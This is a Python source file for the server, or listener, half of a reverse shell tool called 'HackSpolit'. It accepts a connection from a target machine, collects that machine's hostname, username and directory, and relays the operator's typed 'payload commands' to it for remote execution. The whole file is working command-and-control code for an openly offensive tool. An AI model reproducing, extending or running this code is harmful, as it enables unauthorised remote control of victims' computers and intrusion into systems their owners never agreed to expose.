from .TCPParent import TCPParent
from colorama import Fore, init
from typing import Literal
import socket
import json
import sys
init(autoreset=True)


def generalPrint(symbol: str, heading: str, message: str):
    return f"""{Fore.WHITE}[{symbol}] {Fore.LIGHTGREEN_EX}{heading}
{Fore.CYAN}
{message}\n
"""


SYSTEMCOMMAND = ['echo', 'clear', 'cls', 'clean', 'help', 'target endpoint']


class TCPServer(TCPParent):
    def __init__(self, IP: str, PORT: int) -> None:
        super().__init__(IP, PORT)
        self.__IP: str = self.__getVars("__IP")
        self.__PORT: int = self.__getVars("__PORT")
        self.__socket: socket.socket = self.__getVars("__socket")
        self.__currentDir = "~"
        self.__hostname = ''
        self.__username = ''
        self.__programName = 'HackSpolit'
        self.__chunkSize = 1024

    def listen(self) -> None:
        try:
            self.__socket.bind((self.__IP, self.__PORT))
            sys.stdout.write(generalPrint(
                "*",
                "Connection Successful",
                f"""    {self.__IP}:{self.__PORT}\n    http://{self.__IP}:{self.__PORT}"""
            ))

            self.__socket.listen(1)
            client, address = self.__socket.accept()

            response = client.recv(1024).decode()
            if response and response.strip().startswith('x-t'):
                obj = json.loads(response.removeprefix("x-t"))
                self.__currentDir = obj.get("pwd", "~")
                self.__hostname = obj.get("hostname", "hostname-null")
                self.__username = obj.get("username", "username-null")

            sys.stdout.write(generalPrint(
                "+",
                "Connection Accepted",
                f"""    -> {address[0]}:{address[1]}"""
            ))
            self.__handleCommand(client, address)
        except ConnectionRefusedError:
            self.__printErrorAndExit(
                f"Cannot connect to the Host '{self.__IP}:{self.__PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
                f"""    -> {address[0]}:{address[1]}"""
            )
        except ConnectionAbortedError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Aborted",
                "ConnectionAbortedError"
            )
        except ConnectionResetError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Reset",
                "ConnectionResetError"
            )
        except ConnectionError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'",
                "ConnectionError"
            )
        except Exception as e:
            self.__printErrorAndExit(
                f"{e}",
                "Unhandled Error"
            )

    def __handleCommand(self, client: socket.socket, address: tuple[str, int]):
        self.terminalClean("clear")
        self.__styled_print(
            "Execute your Payload Commands (type 'Help' to see available commands).",
            message_type="internal"
        )
        print()
        try:
            while True:
                input_string = self.__getTerminalString()
                command = input(input_string)
                if command.lower() in SYSTEMCOMMAND or command.lower().split(" ")[0] in SYSTEMCOMMAND:
                    returns = self.__handleSystemCommand(command, address)
                    if not returns:
                        print()
                else:
                    returns = self.__handleClientCommand(client, command)
                    if not returns:
                        print()
        except KeyboardInterrupt:
            self.close(client)
            print(
                f"\n\n{Fore.CYAN}{self.__programName} - Keep Thinking outside the Box, Keep Hacking.")
            sys.exit(0)

    def __handleSystemCommand(self, command: str, address: tuple[str, int]):
        if command.lower() == 'help':
            print(f"{Fore.CYAN}Help is not implemented yet!!")  # ! For now

        elif command.lower() in ['cls', 'clear']:
            self.terminalClean('clear')
            return True

        elif command.lower() == 'clean':
            self.terminalClean('clean')
            return True

        elif command.lower().split(" ")[0] == 'echo':
            cmd = command.removeprefix("echo").strip()
            if cmd != '':
                print(f"{cmd}")

        elif command.lower() == 'target endpoint':
            print()
            sys.stdout.write(f"{Fore.CYAN}Target is Listening from \n{Fore.LIGHTCYAN_EX}    IP   -> {address[0]}\n    PORT -> {address[1]}\n")
        else:
            print("Command is not available for now.")

    def __handleClientCommand(self, client: socket.socket, command: str):
        if len(command) > 0:
            if command.lower().strip() == 'pwd':
                command = 'cd'
            self.__send(client, command)
            if command.lower() == 'exit':
                self.close(client)
                print(
                    f"\n{Fore.CYAN}{self.__programName} - Keep Thinking outside the Box, Keep Hacking.")
                sys.exit(0)

            response = self.__readData(client)
            if response.strip() != '':
                if command.lower().startswith("cd") and command.lower().strip() != 'cd':
                    self.__currentDir = response
                    print(f"Directory Changed to {response}")
                else:
                    print(response)
        else:
            print(f"{Fore.CYAN}Empty command doesn't make sense.")

    def __readData(self, client: socket.socket) -> str:
        "TODO: Handle using HEADSIZE"
        response = client.recv(self.__chunkSize)
        return response.decode('utf-8')

    def terminalClean(self, mode: Literal['clean', 'clear']) -> None:
        return super().terminalClean(mode)

    def close(self, client: socket.socket) -> None:
        try:
            client.close()
            self.__socket.close()
        except OSError:
            ...

    def __send(self, client: socket, string: str, printSuccess: bool = False) -> bool:
        return self.__getVars("__send")(client, string, printSuccess)

    def __getVars(self, var_name: str, parentID: str = "_TCPParent") -> str:
        return getattr(self, f"{parentID}{var_name}")

    def __getTerminalString(self):
        return self.__getVars("__getTerminalString")(self.__username, self.__hostname, self.__programName, self.__currentDir)

    def __printErrorAndExit(self, message: str, heading: str | None = None):
        self.__styled_print(message, heading, "error")
        self.__socket.close()
        sys.exit(1)

    def __styled_print(self, message: str, heading: str | None = None, message_type: Literal['internal', 'info', 'okay', 'error'] = 'internal'):
        self.__getVars("__styled_print")(message, heading, message_type)
